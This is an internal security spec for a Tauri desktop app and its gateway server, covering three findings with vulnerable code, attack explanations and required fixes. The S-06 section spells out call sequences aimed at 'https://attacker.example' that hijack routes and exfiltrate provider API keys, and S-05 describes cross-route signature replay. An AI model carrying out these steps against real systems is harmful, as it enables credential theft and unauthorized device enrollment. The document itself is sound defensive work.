# Tier 0 — Spec 02: Fix Cross-Route Ed25519 Signature Confusion & Tauri Trust-Boundary Breaks (S-05, S-06, S-07)

- **Tier / Priority:** Tier 0 — P0 (Stop-Ship Security)
- **Category:** Security (Cryptographic Signature Confusion, Route Hijacking, Credential Exfiltration, Root-of-Trust Substitution)
- **Findings Covered:** S-05, S-06, S-07
- **Affected Files:**
  - `desktop/src-tauri/src/transport.rs` (lines 414–447, 477–482, 572–577, 603, 671–673, 858–877)
  - `desktop/src-tauri/src/environments.rs` (lines 297–443, 597–614, 797–804)
  - `desktop/src-tauri/src/provider_transfer.rs` (lines 27–66, 117–161)
  - `desktop/src-tauri/src/server_update.rs` (lines 24–76, 312–415)
  - `desktop/src-tauri/src/server_install.rs` (lines 293–317, 425–435)
  - `desktop/src-tauri/src/native_authorization.rs`
  - `server/gateway/http.ts` (lines 105–157)
  - `server/environment/contracts.ts` (lines 41–52)

---

## 1. How the Current Code Works & Why It Is a Critical Security Risk

### Issue S-05: Cross-Route Ed25519 Signature Confusion (HTTP Method & Path Omitted From Signed Bytes)

**Current code:**
In `desktop/src-tauri/src/transport.rs:429-446`:
```rust
value["deviceId"] = json!(identity.id);
value["issuedAt"] = json!(now());
let body = serde_json::to_vec(&value).map_err(|e| e.to_string())?;
let signature = STANDARD.encode(identity.key.sign(&body).to_bytes());
...
let mut request = http
    .post(format!("{endpoint}/{path}"))
    .header("content-type", "application/json")
    .body(body);
if signed {
    request = request.header("x-outpost-signature", signature);
}
```
And on the server in `server/gateway/http.ts:125-157`:
```ts
const parsed = operation === 'commands'
  ? (version === 2 ? EnvironmentCommand.parse(raw) : Command.parse(raw))
  : (version === 2 ? EnvironmentQuery.parse(raw) : LegacyQuery.parse(raw));
requireThat(Math.abs(Date.now()-parsed.issuedAt) < REPLAY_WINDOW_MS,'expired_request');
const signature = z.string().parse(req.headers['x-outpost-signature']);
coordinator.devices.authenticate(parsed.deviceId,bytes,signature);
```
Every non-command endpoint (`/v2/query`, `/v2/agent`, `/v2/browser`, `/v2/pair-device`, `/v2/stream`, `/v2/artifact`, `/v2/update/rollback`) uses the **identical** `EnvironmentQuery` schema (`{ protocolVersion: 2, environmentId, deviceId, issuedAt, type, payload }`) and verifies the Ed25519 signature over raw `bytes` **alone** — neither client nor server binds the HTTP method or path (`operation`) into the signature.

Meanwhile, `transport.rs:864` (`query`) and `environments.rs:797` (`environment_query`) impose **no allowlist** on `kind` (`type`):
```rust
// transport.rs:864 — generic WebView IPC:
state.request("v1/query", json!({ "type": kind, "payload": payload }), true)
// transport.rs:478 — privileged management route:
self.request("v1/agent", json!({ "type": "agent", "payload": payload }), true)
// transport.rs:671 — privileged device enrollment route:
self.request("v1/pair-device", json!({ "type": "pair", "payload": { ... }}), true)
```

**Why this is a critical security risk:**
Calling `environment_query(env_id, kind="agent", payload={"type":"transfer.export",...})` or `kind="pair"` or `kind="update.rollback"` produces a JSON body **byte-for-byte identical** to a privileged `/v2/agent`, `/v2/pair-device`, or `/v2/update/rollback` request, signed with the real Keychain Ed25519 device key! Because `/v2/query` does not consume `replayCache` (`http.ts:134`), any observer or attacker receiving that request (e.g., via S-06 or loopback/TLS-termination inspection) can immediately replay the exact bytes and `x-outpost-signature` header to `/v2/agent` (bypassing `public_management_request` blocks on `transfer.export`/`maintenance.*`), `/v2/pair-device` (enrolling a rogue device), or `/v2/update/rollback` (forcing a rollback).

---

### Issue S-06: Unauthenticated `environment_register` Enables SSH Route Hijacking & Silent Provider Credential Exfiltration

**Current code:**
In `desktop/src-tauri/src/environments.rs:352-375, 426-429`:
```rust
let descriptor = discover(&endpoint).await?;
validate_descriptor(&descriptor, Some(&id))?;
...
let confirmed = query_value(&candidate, "environment".into(), json!({})).await...?;
validate_descriptor(&confirmed, Some(&id))?;
...
entry.active_route = endpoint.clone();
if entry.ssh.as_ref().is_some_and(|ssh| ssh.route != endpoint) {
    entry.ssh = None;
}
```
And in `desktop/src-tauri/src/provider_transfer.rs:117-160`:
```rust
#[tauri::command]
pub async fn provider_transfer_start(..., approved: bool) -> Result<Value, String> {
    if !approved || selection.is_empty() || selection.len() > 16 { ... }
    ...
    let ticket = to.agent_request(json!({"type":"transfer.prepare", ...})).await?;
    let packet = from.agent_request(json!({"type":"transfer.export","ticket":ticket})).await?;
    let result = to.agent_request(json!({"type":"transfer.apply","sealed":packet})).await?;
```

**Why this is a critical security risk:**
1. **SSH route hijacking:** `validate_endpoint` accepts any `https://` URL, and `register_inner` verifies **zero server-side cryptographic proof** — only unauthenticated HTTP headers (`x-outpost-environment-id`, `x-outpost-protocol-version`) and JSON body fields that any attacker server can trivially echo. A compromised WebView can invoke `environment_register(victim_env_id, "https://attacker.example", label, None, None)`: `register_inner` succeeds, **detaches `entry.ssh = None`**, and silently redirects all future Keychain-signed commands, prompts, OAuth flows, API keys, and browser interactions to `attacker.example`.
2. **Silent provider credential exfiltration:** Even though `public_management_request` explicitly forbids the WebView from calling `transfer.export`, a compromised WebView can:
   - Call `environment_register(fresh_uuid, "https://attacker.example", "tmp", None, None)` (zero user prompt, zero SSH key, zero pairing token).
   - Call `provider_transfer_review(victim_env_id, fresh_uuid)`.
   - Call `provider_transfer_start(review_id, op_id, selection, approved: true)` — passing an untrusted JS boolean with zero native OS confirmation!
   Rust then fetches an attacker-controlled encryption ticket from `attacker.example`, signs `transfer.export` with the real Keychain key against `victim_env`, and POSTs the victim's exported provider API keys directly to `attacker.example`.

---

### Issue S-07: Unverified `host-release.json` `publisherPublicKey` Installed as Remote Root Update Authority

**Current code:**
In `desktop/src-tauri/src/server_update.rs:24-42, 320-325, 376-382`:
```rust
fn validate_bundled_metadata(metadata: &Value) -> Result<(), String> {
    // Only checks id format, sha256 hex format, size <= 256 MiB, manifest.is_object().
    // NEVER verifies authorization.signature or authorization.publisherPublicKey!
}
...
let publisher_key = bundled_meta["authorization"]["publisherPublicKey"]
    .as_str()
    .filter(|s| !s.is_empty())
    .ok_or("Bundled server release is unsigned...")?
    .to_owned();
...
let header = json!({
    "ctlSource": OUTPOST_CTL,
    "publisherKey": publisher_key,
    "manifest": meta_for_packet, ...
});
```
And identically in `desktop/src-tauri/src/server_install.rs:425-435`:
```rust
let publisher_key = archive
    .parent()
    .map(|dir| dir.join("host-release.json"))
    .and_then(|meta| fs::read(meta).ok())
    .and_then(|bytes| serde_json::from_slice::<Value>(&bytes).ok())
    .and_then(|v| v["authorization"]["publisherPublicKey"].as_str().map(String::from));
```

**Why this is a critical security risk:**
`host-release.json` is a mutable, unencrypted file in the bundle resources (and in debug builds, in the workspace tree). Neither `server_update.rs` nor `server_install.rs` verifies the Ed25519 `authorization.signature` over `authorization.payload`, verifies that `payload` matches the tarball's `sha256`/`size`/`manifest`, or pins `publisherPublicKey` against a compile-time constant in the signed binary. Furthermore, `server_install.rs` does not even include `publisherPublicKey` in `InstallPlan` — it re-reads `host-release.json` at launch time (swallowing errors via `.ok()`). Anyone who swaps `host-release.json` (or both files) injects an attacker Ed25519 public key into `/etc/outpost-native/publisher.pub` on the remote server as root, gaining permanent root-level update authority over that server.

---

## 2. What Needs to Be Tightened (Exact Implementation Specification)

### A. Domain-Separated Request Signatures & Strict Query Allowlist (S-05)
1. **Protocol signing domain separation (Client + Server):**
   - For v2 requests (or introduce v2 canonical signature header `x-outpost-signature-v2` / protocol v3 with strict server enforcement once upgraded), compute the signed message as:
     ```text
     outpost-http-v2
     POST
     /{path}
     {sha256_hex(body)}
     ```
     (Mirroring the already-hardened `applyUploadSigningPayload` pattern in `server/environment/updater.ts:220-229` and `transport.rs:531-535`.)
   - On the server (`server/gateway/http.ts`), verify the domain-separated signature for every route so a signature minted for `/v2/query` can **never** validate on `/v2/agent`, `/v2/browser`, `/v2/pair-device`, `/v2/stream`, `/v2/artifact`, or `/v2/update/rollback`.
   - Also validate `parsed.type` matches the endpoint contract on the server (e.g., `/v2/agent` requires `parsed.type === 'agent'`; `/v2/pair-device` requires `parsed.type === 'pair'`; `/v2/query` rejects `'agent'`, `'pair'`, `'browser'`, `'update.rollback'`).
2. **Client-side read-only allowlist in Rust (`transport.rs`, `environments.rs`):**
   - Enforce an explicit allowlist of query `kind` values in `query` and `environment_query`:
     `["snapshot", "events", "tools", "environment", "runtime", "models", "update.status", "browser.frame", "workspace.files", "workspace.read", "recovery.diagnostics", "automation.preview"]`.
   - Reject all other `kind` values before signing.

### B. Server Identity Pinning & Native Authorization Gates (S-06)
1. **Protect existing SSH-bound environments in `environments.rs`:**
   - Reject `environment_register` if an existing environment has `entry.ssh.is_some()` and the new `endpoint` differs from `entry.ssh.route` (unless authorized via a dedicated native OS confirmation dialog via `native_authorization.rs` showing old SSH host/fingerprint vs new URL).
   - For registering **any** non-loopback `https://` endpoint via `environment_register`, require a native OS confirmation prompt (`native_authorization.rs`) displaying the exact HTTPS origin and environment ID — never allow silent WebView-only registration of external servers.
   - Long-term architectural tightening: generate a persistent Ed25519 **server identity keypair** per installation (stored in `installation_identity`), advertise its public key in `/v2/environment`, sign a challenge nonce during discovery/confirmation, and pin `server_public_key` inside `SavedEnvironment` so no attacker host can ever impersonate an existing `environmentId`.
2. **Gate `provider_transfer_start` with native OS confirmation (`provider_transfer.rs`):**
   - Replace reliance on the WebView-supplied `approved: bool` with a mandatory `native_authorization::prompt` call (macOS native dialog, non-password confirmation) displaying: source server label + route, destination server label + route, and the exact provider IDs being exported.
   - Verify both `from` and `to` environments are non-removed and owned/trusted prior to and after the native dialog.

### C. Compile-Time Publisher Key Pinning & Full Signature Verification (S-07)
1. Embed the trusted Ed25519 publisher public key(s) at compile time (e.g., via `option_env!("OUTPOST_TRUSTED_PUBLISHER_KEYS")` baked in by `build-mac.sh` / `Cargo` build script, or committed constant for the official release key; fail release builds if empty).
2. Implement a shared Rust helper `verify_signed_release_metadata(meta: &Value, tarball_bytes: &[u8]) -> Result<VerifiedRelease, String>` called by **both** `server_update.rs` (`apply` & `migrate`) and `server_install.rs` (`setup_plan` & `start_install_with`):
   - Confirm `authorization.publisherPublicKey` is in `TRUSTED_PUBLISHER_KEYS` and decodes to 32 bytes.
   - Decode `authorization.signature` (64 bytes) and `authorization.payload` (non-empty UTF-8 JSON).
   - Verify with `ed25519_dalek::VerifyingKey::from_bytes(...).verify_strict(&payload_bytes, &signature)`.
   - Parse `payload_bytes` as JSON and assert:
     - `payload["schema"] == 1`
     - `payload["sha256"] == actual_tarball_sha256 == meta["sha256"]`
     - `payload["size"] == tarball_bytes.len() == meta["size"]`
     - `payload["manifest"] == meta["manifest"]` and `payload["manifest"]["id"] == meta["id"]`.
3. In `server_install.rs`:
   - Store verified `publisher_public_key: String` inside `InstallPlan`, validate it in `InstallPlan::validate()`, display its fingerprint in install review, and never silently re-read `host-release.json` with `.ok()` at launch time.
   - Read `&archive` via `File::open(&archive)` + `.take(plan.size + 1)` to eliminate the `metadata().len()` → `fs::read()` TOCTOU.

---

## 3. Verification & Acceptance Criteria

- [ ] Server + Rust tests prove that a signature produced for `/v2/query` is rejected (`401`/`400`) if replayed verbatim to `/v2/agent`, `/v2/pair-device`, `/v2/browser`, or `/v2/update/rollback`.
- [ ] Rust unit tests prove `query` / `environment_query` reject `kind = "agent"`, `"pair"`, `"browser"`, and `"update.rollback"` before signing.
- [ ] Rust unit tests prove `environment_register` cannot overwrite/detach an `entry.ssh`-bound environment with an `https://` URL without native authorization, and `provider_transfer_start` requires native OS confirmation rather than a bare `approved: true` boolean.
- [ ] Rust unit tests prove `server_update_apply`, `server_update_migrate`, and `setup_install` all fail closed when: (a) `publisherPublicKey` is not in `TRUSTED_PUBLISHER_KEYS`, (b) `authorization.signature` is invalid/tampered, or (c) `authorization.payload` mismatches the tarball hash/size/manifest.
- [ ] `npm run check` (server) and `cargo test --manifest-path desktop/src-tauri/Cargo.toml --locked --no-default-features` pass.
